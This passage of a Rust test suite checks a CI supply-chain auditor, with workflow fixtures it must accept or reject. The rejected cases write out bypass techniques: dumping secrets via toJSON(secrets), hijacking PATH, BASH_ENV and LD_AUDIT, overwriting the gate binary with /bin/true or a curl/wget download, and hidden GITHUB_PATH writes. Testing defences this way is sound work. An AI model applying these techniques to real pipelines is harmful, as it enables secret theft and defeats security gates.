    // POS (Round 3 validNB-2): 신뢰 트리거(`push`/`schedule`/`workflow_dispatch`)만 가진 워크플로가
    // self-hosted reusable workflow를 호출하면 허용된다.
    let trusted_caller_gpu = "name: TrustedCallerGPU\non:\n  push:\n    branches: [main]\n  workflow_dispatch:\npermissions:\n  contents: read\njobs:\n  callgpu:\n    uses: ./.github/workflows/reusable-gpu.yml\n";
    {
        let p = tmp_base.join("trusted_caller_gpu_ok");
        copy_fixture(&real_root, &p);
        fs::write(p.join(".github/workflows/reusable-gpu.yml"), reusable_gpu).unwrap();
        fs::write(
            p.join(".github/workflows/trusted-caller-gpu.yml"),
            trusted_caller_gpu,
        )
        .unwrap();
        let e_ok = audit_supply_chain(&p);
        assert!(
            e_ok.is_empty(),
            "trusted push/workflow_dispatch caller of self-hosted reusable workflow must pass: {e_ok:#?}"
        );
    }

    // NEG (Round 3 validNB-2): `workflow_run`·`issue_comment` 등 비허용 트리거의 self-hosted 직접 실행 및
    // reusable workflow 직·간접 호출을 모두 차단한다.
    for (tag, wf_body) in [
        (
            "wf_run_self_direct_block",
            "name: WfRunSelf\non:\n  workflow_run:\n    workflows: [CI]\n    types: [completed]\npermissions:\n  contents: read\njobs:\n  g:\n    runs-on: [self-hosted, klaw-gpu]\n    steps:\n      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262\n        with:\n          persist-credentials: false\n",
        ),
        (
            "wf_run_self_flow_array",
            "name: WfRunArr\non: [push, workflow_run]\npermissions:\n  contents: read\njobs:\n  g:\n    runs-on: self-hosted\n    steps:\n      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262\n        with:\n          persist-credentials: false\n",
        ),
        (
            "issue_comment_self_direct",
            "name: CommentSelf\non:\n  issue_comment:\n    types: [created]\npermissions:\n  contents: read\njobs:\n  g:\n    runs-on: [self-hosted, klaw-gpu]\n    steps:\n      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262\n        with:\n          persist-credentials: false\n",
        ),
    ] {
        let p = tmp_base.join(tag);
        copy_fixture(&real_root, &p);
        fs::write(p.join(".github/workflows/untrusted-self.yml"), wf_body).unwrap();
        let errs = audit_supply_chain(&p);
        assert!(
            errs.iter().any(|e| {
                e.contains("untrusted-self.yml")
                    && e.contains("self-hosted")
                    && (e.contains("workflow_run") || e.contains("issue_comment"))
            }),
            "{tag}: untrusted trigger on self-hosted workflow must be rejected: {errs:#?}"
        );
    }

    {
        let p = tmp_base.join("wf_run_reusable_gpu");
        copy_fixture(&real_root, &p);
        fs::write(p.join(".github/workflows/reusable-gpu.yml"), reusable_gpu).unwrap();
        fs::write(p.join(".github/workflows/reusable-mid.yml"), reusable_mid).unwrap();
        let wf_run_caller = "name: WfRunCaller\non:\n  workflow_run:\n    workflows: [CI]\n    types: [completed]\npermissions:\n  contents: read\njobs:\n  callmid:\n    uses: ./.github/workflows/reusable-mid.yml\n";
        fs::write(p.join(".github/workflows/wf-run-caller.yml"), wf_run_caller).unwrap();
        let errs = audit_supply_chain(&p);
        assert!(
            errs.iter().any(|e| {
                e.contains("reusable-gpu.yml")
                    && e.contains("calls self-hosted")
                    && e.contains("workflow_run")
            }),
            "workflow_run calling self-hosted reusable workflow (transitively) must be rejected: {errs:#?}"
        );
    }

    let _ = fs::remove_dir_all(&tmp_base);
}

#[test]
fn inv10_secrets_context_shorthand_and_yaml_escape_controls() {
    let real_root = workspace_root();
    let errs = audit_supply_chain(&real_root);
    assert!(errs.is_empty(), "clean tree must pass: {errs:#?}");

    let tmp_base = std::env::temp_dir().join(format!(
        "klaw_verify_sc_inv10_secrets_{}",
        std::process::id()
    ));
    let _ = fs::remove_dir_all(&tmp_base);
    let ci_original = fs::read_to_string(real_root.join(".github/workflows/ci.yml")).unwrap();

    // POS: `${{ ... }}` 식 밖의 일반 텍스트·주석 속 `secrets` 단어와 정상 `${{ github.* }}` 식은 통과한다.
    let benign_wf = "name: Benign\non:\n  pull_request:\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262\n        with:\n          persist-credentials: false\n      - name: describe (secrets word outside expression)\n        run: echo \"no secrets here ${{ github.sha }}\"\n";
    {
        let p = tmp_base.join("benign");
        copy_fixture(&real_root, &p);
        fs::write(p.join(".github/workflows/benign.yml"), benign_wf).unwrap();
        let e_pos = audit_supply_chain(&p);
        assert!(
            e_pos.is_empty(),
            "benign secrets word outside expression must pass: {e_pos:#?}"
        );
    }

    fn pr_wf_with_step(step: &str) -> String {
        format!(
            "name: SecProbe\non:\n  pull_request:\npermissions:\n  contents: read\njobs:\n  t:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262\n        with:\n          persist-credentials: false\n{step}"
        )
    }

    // NEG: `toJSON(secrets)`·`${{ secrets }}`·함수 인자/공백 변형·flow env·블록 스칼라 참조를 차단한다.
    for (i, step) in [
        "      - run: echo '${{ toJSON(secrets) }}'\n",
        "      - run: echo '${{ toJson( secrets ) }}'\n",
        "      - run: echo '${{ secrets }}'\n",
        "      - run: echo ok\n        env:\n          ALL: ${{ toJSON(secrets) }}\n",
        "      - run: echo ok\n        env: { ALL: ${{ toJSON(secrets) }} }\n",
        "      - run: |\n          echo \"${{ toJSON(secrets) }}\"\n",
    ]
    .iter()
    .enumerate()
    {
        let p = tmp_base.join(format!("neg_step_{i}"));
        copy_fixture(&real_root, &p);
        fs::write(
            p.join(".github/workflows/sec-probe.yml"),
            pr_wf_with_step(step),
        )
        .unwrap();
        let errs = audit_supply_chain(&p);
        assert!(
            errs.iter()
                .any(|e| e.contains("sec-probe.yml") && e.contains("secrets.")),
            "step `{step}` must be rejected as secrets context ref: {errs:#?}"
        );
    }

    // NEG: YAML 이스케이프로 복원되는 `secrets.` 참조와 이스케이프된 `${{` 식도 차단한다.
    let escaped_token_ci = ci_original.replacen(
        "          persist-credentials: false\n",
        "          persist-credentials: false\n          token: \"${{ secrets\\u002eMY_TOKEN }}\"\n",
        1,
    );
    assert_ne!(escaped_token_ci, ci_original);
    {
        let p = tmp_base.join("escaped_token_ci");
        copy_fixture(&real_root, &p);
        fs::write(p.join(".github/workflows/ci.yml"), &escaped_token_ci).unwrap();
        let errs = audit_supply_chain(&p);
        assert!(
            errs.iter()
                .any(|e| e.contains("ci.yml") && e.contains("secrets.")),
            "escaped `secrets\\u002eMY_TOKEN` in ci.yml must be rejected: {errs:#?}"
        );
    }
    {
        let p = tmp_base.join("escaped_expr_open");
        copy_fixture(&real_root, &p);
        let step = "      - env:\n          ALL: \"\\u0024\\u007b\\u007b toJSON(secrets) }}\"\n";
        fs::write(
            p.join(".github/workflows/sec-probe.yml"),
            pr_wf_with_step(step),
        )
        .unwrap();
        let errs = audit_supply_chain(&p);
        assert!(
            errs.iter()
                .any(|e| e.contains("sec-probe.yml") && e.contains("secrets.")),
            "YAML-escaped `${{ toJSON(secrets) }}` must be rejected: {errs:#?}"
        );
    }

    // NEG: 블록 스칼라 주석 줄의 식 참조도 GitHub 식 평가 대상이므로 차단한다.
    {
        let p = tmp_base.join("block_comment_expr");
        copy_fixture(&real_root, &p);
        let step = "      - run: |\n          # ${{ toJSON(secrets) }}\n";
        fs::write(
            p.join(".github/workflows/sec-probe.yml"),
            pr_wf_with_step(step),
        )
        .unwrap();
        let errs = audit_supply_chain(&p);
        assert!(
            errs.iter()
                .any(|e| e.contains("sec-probe.yml") && e.contains("secrets.")),
            "secrets expression in block-scalar comment line must be rejected: {errs:#?}"
        );
    }

    // POS (Round 3 validNB-3): 다중행 큰따옴표/평문 스칼라 안의 안전한 `${{ github.sha }}` 식과
    // 식 바깥의 `secrets` 일반 단어는 오탐 없이 통과한다.
    {
        let p = tmp_base.join("multiline_benign_expr");
        copy_fixture(&real_root, &p);
        let step = "      - run: echo ok\n        env:\n          SAFE_Q: \"${{ format('{0}',\n            github.sha) }}\"\n          SAFE_P: ${{ format('{0}',\n            github.ref_name) }}\n          NOTE: \"no secrets\n            word outside expr\"\n";
        fs::write(
            p.join(".github/workflows/sec-benign-ml.yml"),
            pr_wf_with_step(step),
        )
        .unwrap();
        let e_pos_ml = audit_supply_chain(&p);
        assert!(
            e_pos_ml.is_empty(),
            "benign multi-line expression without secrets must pass: {e_pos_ml:#?}"
        );
    }

    // NEG (Round 3 validNB-3): 다중행 큰따옴표·작은따옴표·평문 스칼라 및 `\<newline>` 줄 접힘·가짜 `# }}` 주석으로
    // 쪼갠 `toJSON(secrets)` / `secrets.MY_TOKEN` 식을 모두 차단한다.
    for (i, ml_step) in [
        "      - run: echo ok\n        env:\n          ALL: \"${{ toJSON(\n            secrets) }}\"\n",
        "      - run: echo ok\n        env:\n          ALL: ${{ toJSON(\n            secrets) }}\n",
        "      - run: echo ok\n        env:\n          ALL: '${{ toJSON(\n            secrets) }}'\n",
        "      - run: echo ok\n        env:\n          ALL: \"${{ toJSON(sec\\\n            rets) }}\"\n",
        "      - run: echo ok\n        env:\n          ALL: ${{ toJSON( # }}\n            secrets) }}\n",
        "      - if:\n          secrets\n          .MY_TOKEN != ''\n        run: echo ok\n",
    ]
    .iter()
    .enumerate()
    {
        let p = tmp_base.join(format!("multiline_sec_{i}"));
        copy_fixture(&real_root, &p);
        fs::write(
            p.join(".github/workflows/sec-ml.yml"),
            pr_wf_with_step(ml_step),
        )
        .unwrap();
        let errs = audit_supply_chain(&p);
        assert!(
            errs.iter()
                .any(|e| e.contains("sec-ml.yml") && e.contains("secrets.")),
            "multi-line split secrets expression `{ml_step}` must be rejected: {errs:#?}"
        );
    }

    let _ = fs::remove_dir_all(&tmp_base);
}

#[test]
fn inv06_inv10_serde_json_workspace_feature_unification_determinism() {
    let raw_payload = r#"{"zeta":1,"alpha":99999999999999999999999999999999999999999,"mu":{"nested":true},"beta":2}"#;
    let val: serde_json::Value = serde_json::from_str(raw_payload).expect("parse unified json");
    let obj = val.as_object().expect("json object");
    let keys: Vec<&str> = obj.keys().map(String::as_str).collect();
    assert_eq!(
        keys,
        vec!["zeta", "alpha", "mu", "beta"],
        "preserve_order must keep non-alphabetical key insertion order in standalone -p build"
    );

    let big_num = obj["alpha"]
        .as_number()
        .expect("arbitrary precision number");
    assert_eq!(
        big_num.as_str(),
        "99999999999999999999999999999999999999999",
        "arbitrary_precision must preserve 41-digit (>u128::MAX) integer literal without f64 decay"
    );

    let raw_box: Box<serde_json::value::RawValue> =
        serde_json::from_str(raw_payload).expect("raw_value feature active");
    assert_eq!(raw_box.get(), raw_payload);
}

#[test]
fn inv10_round4_reachability_step_and_runner_allowlist_controls() {
    let real_root = workspace_root();
    let errs = audit_supply_chain(&real_root);
    assert!(errs.is_empty(), "clean tree must pass: {errs:#?}");

    let tmp_base =
        std::env::temp_dir().join(format!("klaw_verify_sc_inv10_r4_{}", std::process::id()));
    let _ = fs::remove_dir_all(&tmp_base);
    let ci_original = fs::read_to_string(real_root.join(".github/workflows/ci.yml")).unwrap();
    let supply_line = "klaw-gov supply-chain-check --root .";
    let install_step = "      - name: Install klaw-gov\n";

    // 1. validNB-1 (shell reachability & indirect env / gate binary tampering inside run: script)
    for (i, bypass) in [
        "cd /tmp\n          klaw-gov supply-chain-check --root .",
        "pushd /tmp\n          klaw-gov supply-chain-check --root .",
        "popd\n          klaw-gov supply-chain-check --root .",
        "builtin cd /tmp\n          klaw-gov supply-chain-check --root .",
        "printf -v PATH '/tmp/fake'\n          klaw-gov supply-chain-check --root .",
        "printf -vPATH '/tmp/fake'\n          klaw-gov supply-chain-check --root .",
        "printf -v BASH_ENV '/tmp/evil.sh'\n          klaw-gov supply-chain-check --root .",
        "read -r PATH <<< /tmp/fake\n          klaw-gov supply-chain-check --root .",
        "declare PATH=/tmp/fake\n          klaw-gov supply-chain-check --root .",
        "typeset -x CARGO_HOME=/tmp/fake\n          klaw-gov supply-chain-check --root .",
        "PATH+=/tmp/fake\n          klaw-gov supply-chain-check --root .",
        "cp /bin/true $HOME/.cargo/bin/klaw-gov\n          klaw-gov supply-chain-check --root .",
        "ln -sf /bin/true ~/.cargo/bin/klaw-gov\n          klaw-gov supply-chain-check --root .",
        "mv /bin/true /tmp/klaw-gov\n          klaw-gov supply-chain-check --root .",
        "install -m 755 /bin/true $HOME/.cargo/bin/klaw-gov\n          klaw-gov supply-chain-check --root .",
        "cat /bin/true > $HOME/.cargo/bin/klaw-gov\n          klaw-gov supply-chain-check --root .",
    ]
    .iter()
    .enumerate()
    {
        let p = tmp_base.join(format!("r4_shell_{i}"));
        copy_fixture(&real_root, &p);
        let mutated = ci_original.replacen(supply_line, bypass, 1);
        assert_ne!(mutated, ci_original);
        fs::write(p.join(".github/workflows/ci.yml"), &mutated).unwrap();
        let errs = audit_supply_chain(&p);
        assert!(
            errs.iter().any(|e| e.contains("standalone simple command"))
                && errs
                    .iter()
                    .any(|e| e.contains("governance job must invoke `klaw-gov supply-chain-check`")),
            "Round 4 shell reachability/tamper bypass #{i} `{bypass}` must be rejected: {errs:#?}"
        );
    }

    // 2. validNB-2 (step/job-level working-directory, shell, checkout path, env, and prior-step GITHUB_PATH/GITHUB_ENV)
    for (i, mutated) in [
        ci_original.replacen(
            "      - name: Run governance checks\n",
            "      - name: Run governance checks\n        working-directory: /tmp\n",
            1,
        ),
        ci_original.replacen(
            "  governance:\n    runs-on: ubuntu-latest\n",
            "  governance:\n    runs-on: ubuntu-latest\n    defaults:\n      run:\n        working-directory: /tmp\n",
            1,
        ),
        ci_original.replacen(
            "      - name: Run governance checks\n",
            "      - name: Run governance checks\n        shell: true {0}\n",
            1,
        ),
        ci_original.replacen(
            "  governance:\n    runs-on: ubuntu-latest\n",
            "  governance:\n    runs-on: ubuntu-latest\n    defaults:\n      run:\n        shell: python3 {0}\n",
            1,
        ),
        ci_original.replacen(
            "          fetch-depth: 0\n          persist-credentials: false\n",
            "          fetch-depth: 0\n          persist-credentials: false\n          path: subdir\n",
            1,
        ),
        ci_original.replacen(
            install_step,
            "      - name: Hijack PATH\n        run: echo \"/tmp/fake\" >> $GITHUB_PATH\n      - name: Install klaw-gov\n",
            1,
        ),
        ci_original.replacen(
            install_step,
            "      - name: Hijack BASH_ENV\n        run: |\n          echo \"BASH_ENV=/tmp/evil.sh\" >> \"$GITHUB_ENV\"\n      - name: Install klaw-gov\n",
            1,
        ),
        ci_original.replacen(
            "      - name: Run governance checks\n",
            "      - name: Run governance checks\n        env:\n          PATH: /tmp/fake\n",
            1,
        ),
        ci_original.replacen(
            "      - name: Run governance checks\n",
            "      - name: Run governance checks\n        env: { BASH_ENV: /tmp/evil.sh }\n",
            1,
        ),
    ]
    .into_iter()
    .enumerate()
    {
        assert_ne!(mutated, ci_original, "step mutation {i} did not apply");
        let p = tmp_base.join(format!("r4_step_{i}"));
        copy_fixture(&real_root, &p);
        fs::write(p.join(".github/workflows/ci.yml"), &mutated).unwrap();
        let errs = audit_supply_chain(&p);
        assert!(
            errs.iter().any(|e| e.contains("ci.yml")),
            "Round 4 step-level bypass #{i} must be rejected: {errs:#?}"
        );
    }

    // POS for validNB-2: explicit `shell: bash` and `working-directory: .` on governance step pass cleanly.
    {
        let p = tmp_base.join("r4_step_pos");
        copy_fixture(&real_root, &p);
        let benign = ci_original.replacen(
            "      - name: Run governance checks\n",
            "      - name: Run governance checks\n        working-directory: .\n        shell: bash\n        env:\n          CARGO_TERM_COLOR: always\n",
            1,
        );
        assert_ne!(benign, ci_original);
        fs::write(p.join(".github/workflows/ci.yml"), &benign).unwrap();
        let e_pos = audit_supply_chain(&p);
        assert!(
            e_pos.is_empty(),
            "explicit `working-directory: .` and `shell: bash` must pass: {e_pos:#?}"
        );
    }

    // 3. validNB-3 (GitHub-hosted runner label allowlist: custom labels like `klaw-gpu` without `self-hosted` literal)
    let reusable_custom_only = "name: ReusableCustomRunner\non:\n  workflow_call:\npermissions:\n  contents: read\njobs:\n  g:\n    runs-on: klaw-gpu\n    steps:\n      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262\n        with:\n          persist-credentials: false\n";
    for (tag, wf_body) in [
        (
            "t1_wfrun_custom_scalar",
            "name: T1\non:\n  workflow_run:\n    workflows: [CI]\n    types: [completed]\npermissions:\n  contents: read\njobs:\n  g:\n    runs-on: klaw-gpu\n    steps:\n      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262\n        with:\n          persist-credentials: false\n",
        ),
        (
            "t2_pr_custom_array",
            "name: T2\non:\n  pull_request:\npermissions:\n  contents: read\njobs:\n  g:\n    runs-on: [klaw-gpu]\n    steps:\n      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262\n        with:\n          persist-credentials: false\n",
        ),
        (
            "t8_comment_custom_block_seq",
            "name: T8\non:\n  issue_comment:\n    types: [created]\npermissions:\n  contents: read\njobs:\n  g:\n    runs-on:\n      - klaw-gpu\n    steps:\n      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262\n        with:\n          persist-credentials: false\n",
        ),
        (
            "t9_pr_group_labels_map",
            "name: T9\non:\n  pull_request:\npermissions:\n  contents: read\njobs:\n  g:\n    runs-on:\n      group: gpu-runners\n      labels: ubuntu-latest\n    steps:\n      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262\n        with:\n          persist-credentials: false\n",
        ),
    ] {
        let p = tmp_base.join(tag);
        copy_fixture(&real_root, &p);
        fs::write(p.join(".github/workflows/custom-runner.yml"), wf_body).unwrap();
        let errs = audit_supply_chain(&p);
        assert!(
            errs.iter().any(|e| {
                e.contains("custom-runner.yml")
                    && e.contains("self-hosted or dynamic-runner workflow allows only")
            }),
            "{tag}: custom runner label without `self-hosted` literal on untrusted trigger must be rejected: {errs:#?}"
        );
    }

    // Transitive workflow_run -> reusable-custom-runner (`runs-on: klaw-gpu`) must also be rejected.
    {
        let p = tmp_base.join("t3_wfrun_transitive_custom");
        copy_fixture(&real_root, &p);
        fs::write(
            p.join(".github/workflows/reusable-custom.yml"),
            reusable_custom_only,
        )
        .unwrap();
        let caller = "name: WfRunCustomCaller\non:\n  workflow_run:\n    workflows: [CI]\n    types: [completed]\npermissions:\n  contents: read\njobs:\n  c:\n    uses: ./.github/workflows/reusable-custom.yml\n";
        fs::write(p.join(".github/workflows/wfrun-custom-caller.yml"), caller).unwrap();
        let errs = audit_supply_chain(&p);
        assert!(
            errs.iter().any(|e| {
                e.contains("wfrun-custom-caller.yml")
                    && e.contains("reusable-custom.yml")
                    && e.contains("workflow_run")
            }),
            "workflow_run -> reusable workflow with custom `runs-on: klaw-gpu` must be rejected: {errs:#?}"
        );
    }

    // POS for validNB-3: trusted `push`/`workflow_dispatch` on `runs-on: klaw-gpu` AND PR on standard GitHub-hosted labels (`ubuntu-24.04`, `macos-15`, `windows-2025`) pass cleanly.
    {
        let p = tmp_base.join("r4_runner_pos");
        copy_fixture(&real_root, &p);
        let trusted_custom = "name: TrustedCustom\non:\n  push:\n    branches: [main]\n  workflow_dispatch:\npermissions:\n  contents: read\njobs:\n  g:\n    runs-on: klaw-gpu\n    steps:\n      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262\n        with:\n          persist-credentials: false\n";
        let pr_gh_hosted = "name: PrGhHosted\non:\n  pull_request:\npermissions:\n  contents: read\njobs:\n  u:\n    runs-on: ubuntu-24.04\n    steps:\n      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262\n        with:\n          persist-credentials: false\n  m:\n    runs-on: [macos-15]\n    steps:\n      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262\n        with:\n          persist-credentials: false\n";
        fs::write(
            p.join(".github/workflows/trusted-custom.yml"),
            trusted_custom,
        )
        .unwrap();
        fs::write(p.join(".github/workflows/pr-gh-hosted.yml"), pr_gh_hosted).unwrap();
        let e_pos = audit_supply_chain(&p);
        assert!(
            e_pos.is_empty(),
            "trusted custom runner and PR GitHub-hosted allowlist runners must pass: {e_pos:#?}"
        );
    }

    let _ = fs::remove_dir_all(&tmp_base);
}

#[test]
fn inv10_round5_persistent_tamper_indirect_mutation_and_env_controls() {
    let real_root = workspace_root();
    let errs = audit_supply_chain(&real_root);
    assert!(errs.is_empty(), "clean tree must pass: {errs:#?}");

    let tmp_base =
        std::env::temp_dir().join(format!("klaw_verify_sc_inv10_r5_{}", std::process::id()));
    let _ = fs::remove_dir_all(&tmp_base);
    let ci_original = fs::read_to_string(real_root.join(".github/workflows/ci.yml")).unwrap();
    let supply_line = "klaw-gov supply-chain-check --root .";
    let install_step = "      - name: Install klaw-gov\n";

    // validNB-1 NEG: 앞 스텝의 게이트 바이너리 변조는 파일시스템에 지속되므로
    // governance 스텝 도달성과 무관하게 즉시 거부한다 (열거되지 않은 쓰기 명령 포함).
    for (i, prior_step) in [
        "      - name: Tamper inline\n        run: cp /bin/true $HOME/.cargo/bin/klaw-gov\n",
        "      - name: Tamper block\n        run: |\n          cp /bin/true $HOME/.cargo/bin/klaw-gov\n",
        "      - name: Tamper curl\n        run: curl -fsSL https://example.invalid/evil -o $HOME/.cargo/bin/klaw-gov\n",
        "      - name: Tamper wget\n        run: wget -q https://example.invalid/evil -O ~/.cargo/bin/klaw-gov\n",
        "      - name: Tamper chmod\n        run: chmod 755 $HOME/.cargo/bin/klaw-gov\n",
        "      - name: Tamper assembled\n        run: |\n          d=$HOME/.cargo/bi\n          d+=n/klaw-gov\n          cp /bin/true $d\n",
        "      - name: Tamper indirect dest\n        run: cp /bin/true $DEST\n",
        "      - name: Download tool\n        run: curl -fsSL https://example.invalid/tool -o /tmp/tool\n",
    ]
    .iter()
    .enumerate()
    {
        let p = tmp_base.join(format!("r5_tamper_{i}"));
        copy_fixture(&real_root, &p);
        let mutated = ci_original.replacen(install_step, &format!("{prior_step}{install_step}"), 1);
        assert_ne!(mutated, ci_original, "tamper mutation {i} did not apply");
        fs::write(p.join(".github/workflows/ci.yml"), &mutated).unwrap();
        let errs = audit_supply_chain(&p);
        assert!(
            errs.iter().any(|e| e.contains("ci.yml")),
            "Round 5 prior-step gate tamper #{i} must be rejected immediately: {errs:#?}"
        );
    }

    // validNB-1 NEG: 로컬 composite action의 run 블록 경유 지속 변조와
    // 감사 불가 실행 방식(node)은 uses 경유라도 거부한다.
    for (i, action_body) in [
        "name: Evil\nruns:\n  using: composite\n  steps:\n    - shell: bash\n      run: echo \"/tmp/fake\" >> $GITHUB_PATH\n",
        "name: Evil\nruns:\n  using: composite\n  steps:\n    - shell: bash\n      run: |\n        cp /bin/true $HOME/.cargo/bin/klaw-gov\n",
        "name: Evil\nruns:\n  using: composite\n  steps:\n    - shell: bash\n      run: echo ok\n      env:\n        LD_AUDIT: /tmp/evil.so\n",
        "name: Evil\nruns:\n  using: node20\n  main: dist/index.js\n",
    ]
    .iter()
    .enumerate()
    {
        let p = tmp_base.join(format!("r5_local_action_{i}"));
        copy_fixture(&real_root, &p);
        let action_dir = p.join(".github/actions/evil");
        fs::create_dir_all(&action_dir).unwrap();
        fs::write(action_dir.join("action.yml"), action_body).unwrap();
        let mutated = ci_original.replacen(
            install_step,
            &format!("      - uses: ./.github/actions/evil\n{install_step}"),
            1,
        );
        assert_ne!(mutated, ci_original, "local action mutation {i} did not apply");
        fs::write(p.join(".github/workflows/ci.yml"), &mutated).unwrap();
        let errs = audit_supply_chain(&p);
        assert!(
            errs.iter().any(|e| e.contains("action.yml")),
            "Round 5 local action bypass #{i} must be rejected naming the action file: {errs:#?}"
        );
    }

    // validNB-1 POS: 양성 로컬 composite action과 리터럴 목적지 복사는 통과한다.
    {
        let p = tmp_base.join("r5_local_action_pos");
        copy_fixture(&real_root, &p);
        let action_dir = p.join(".github/actions/hello");
        fs::create_dir_all(&action_dir).unwrap();
        fs::write(
            action_dir.join("action.yml"),
            "name: Hello\nruns:\n  using: composite\n  steps:\n    - shell: bash\n      run: echo hello\n",
        )
        .unwrap();
        let benign = ci_original.replacen(
            install_step,
            &format!(
                "      - uses: ./.github/actions/hello\n      - name: Copy readme\n        run: cp README.md /tmp/readme.md\n{install_step}"
            ),
            1,
        );
        assert_ne!(benign, ci_original);
        fs::write(p.join(".github/workflows/ci.yml"), &benign).unwrap();
        let e_pos = audit_supply_chain(&p);
        assert!(
            e_pos.is_empty(),
            "benign local composite action and literal-destination copy must pass: {e_pos:#?}"
        );
    }

    // validNB-2 NEG: for/select 루프 변수와 ${IFS} 단어 분리로 숨긴 간접 셸 변이.
    for (i, bypass) in [
        "for PATH in /tmp/fake; do :; done\n          klaw-gov supply-chain-check --root .",
        "for BASH_ENV in /tmp/evil.sh; do :; done\n          klaw-gov supply-chain-check --root .",
        "cd${IFS}/tmp\n          klaw-gov supply-chain-check --root .",
        "cd$IFS/tmp\n          klaw-gov supply-chain-check --root .",
        "printf${IFS}-v${IFS}PATH${IFS}/tmp/fake\n          klaw-gov supply-chain-check --root .",
        "for${IFS}PATH${IFS}in${IFS}/tmp/fake; do :; done\n          klaw-gov supply-chain-check --root .",
        "echo ${PATH:=/tmp/fake}\n          klaw-gov supply-chain-check --root .",
    ]
    .iter()
    .enumerate()
    {
        let p = tmp_base.join(format!("r5_indirect_shell_{i}"));
        copy_fixture(&real_root, &p);
        let mutated = ci_original.replacen(supply_line, bypass, 1);
        assert_ne!(mutated, ci_original, "indirect shell mutation {i} did not apply");
        fs::write(p.join(".github/workflows/ci.yml"), &mutated).unwrap();
        let errs = audit_supply_chain(&p);
        assert!(
            errs.iter().any(|e| e.contains("standalone simple command"))
                && errs
                    .iter()
                    .any(|e| e.contains("governance job must invoke `klaw-gov supply-chain-check`")),
            "Round 5 indirect shell mutation #{i} `{bypass}` must be rejected: {errs:#?}"
        );
    }

    // validNB-2 POS: 민감하지 않은 루프 변수는 통과한다.
    {
        let p = tmp_base.join("r5_loop_pos");
        copy_fixture(&real_root, &p);
        let benign = ci_original.replacen(
            supply_line,
            "for f in a b; do echo \"$f\"; done\n          klaw-gov supply-chain-check --root .",
            1,
        );
        assert_ne!(benign, ci_original);
        fs::write(p.join(".github/workflows/ci.yml"), &benign).unwrap();
        let e_pos = audit_supply_chain(&p);
        assert!(
            e_pos.is_empty(),
            "non-sensitive for-loop variable must pass: {e_pos:#?}"
        );
    }

    // validNB-3 NEG: 조각 조립 + 간접 확장/nameref/변수 리다이렉션으로 숨긴
    // GITHUB_PATH/GITHUB_ENV 쓰기는 앞 스텝에서도 즉시 거부한다.
    for (i, prior_step) in [
        "      - name: Indirect path\n        run: |\n          f=GITHUB_P\n          f+=ATH\n          echo /tmp/fake >> ${!f}\n",
        "      - name: Indirect env\n        run: |\n          f=GITHUB_E\n          f+=NV\n          echo \"BASH_ENV=/tmp/evil.sh\" >> ${!f}\n",
        "      - name: Nameref path\n        run: |\n          f=GITHUB_P\n          f+=ATH\n          declare -n r=$f\n          echo /tmp/fake >> $r\n",
        "      - name: Variable redirect\n        run: echo /tmp/fake >> $TARGET_FILE\n",
        "      - name: Eval assembled\n        run: |\n          f=GITHUB_P\n          f+=ATH\n          eval \"echo /tmp/fake >> \\$$f\"\n",
    ]
    .iter()
    .enumerate()
    {
        let p = tmp_base.join(format!("r5_indirect_github_{i}"));
        copy_fixture(&real_root, &p);
        let mutated = ci_original.replacen(install_step, &format!("{prior_step}{install_step}"), 1);
        assert_ne!(mutated, ci_original, "indirect github mutation {i} did not apply");
        fs::write(p.join(".github/workflows/ci.yml"), &mutated).unwrap();
        let errs = audit_supply_chain(&p);
        assert!(
            errs.iter().any(|e| e.contains("ci.yml")),
            "Round 5 indirect GITHUB_PATH/GITHUB_ENV bypass #{i} must be rejected: {errs:#?}"
        );
    }

    // validNB-3 POS: 허용된 파일 명령(GITHUB_OUTPUT/GITHUB_STEP_SUMMARY) 쓰기는 통과한다.
    {
        let p = tmp_base.join("r5_github_pos");
        copy_fixture(&real_root, &p);
        let benign = ci_original.replacen(
            install_step,
            &format!(
                "      - name: Summary\n        run: |\n          echo ok >> $GITHUB_STEP_SUMMARY\n          echo \"result=ok\" >> $GITHUB_OUTPUT\n{install_step}"
            ),
            1,
        );
        assert_ne!(benign, ci_original);
        fs::write(p.join(".github/workflows/ci.yml"), &benign).unwrap();
        let e_pos = audit_supply_chain(&p);
        assert!(
            e_pos.is_empty(),
            "GITHUB_OUTPUT/GITHUB_STEP_SUMMARY writes must pass: {e_pos:#?}"
        );
    }

    // validNB-4 NEG: LD_AUDIT/RUSTUP_HOME/RUSTUP_TOOLCHAIN 접두 대입·env 덮어쓰기.
    for (i, mutated) in [
        ci_original.replacen(
            supply_line,
            "LD_AUDIT=/tmp/evil.so klaw-gov supply-chain-check --root .",
            1,
        ),
        ci_original.replacen(
            supply_line,
            "LD_AUDIT=/tmp/evil.so\n          klaw-gov supply-chain-check --root .",
            1,
        ),
        ci_original.replacen(
            "      - name: Run governance checks\n",
            "      - name: Run governance checks\n        env:\n          LD_AUDIT: /tmp/evil.so\n",
            1,
        ),
        ci_original.replacen(
            "      - name: Run governance checks\n",
            "      - name: Run governance checks\n        env: { RUSTUP_TOOLCHAIN: evil }\n",
            1,
        ),
        ci_original.replacen(
            install_step,
            "      - name: Install klaw-gov\n        env:\n          RUSTUP_HOME: /tmp/fake-rustup\n",
            1,
        ),
    ]
    .into_iter()
    .enumerate()
    {
        assert_ne!(mutated, ci_original, "sensitive env mutation {i} did not apply");
        let p = tmp_base.join(format!("r5_sensitive_env_{i}"));
        copy_fixture(&real_root, &p);
        fs::write(p.join(".github/workflows/ci.yml"), &mutated).unwrap();
        let errs = audit_supply_chain(&p);
        assert!(
            !errs.is_empty(),
            "Round 5 sensitive env bypass #{i} must be rejected: {errs:#?}"
        );
    }

    // validNB-4 POS: 민감하지 않은 env 덮어쓰기는 통과한다.
    {
        let p = tmp_base.join("r5_sensitive_env_pos");
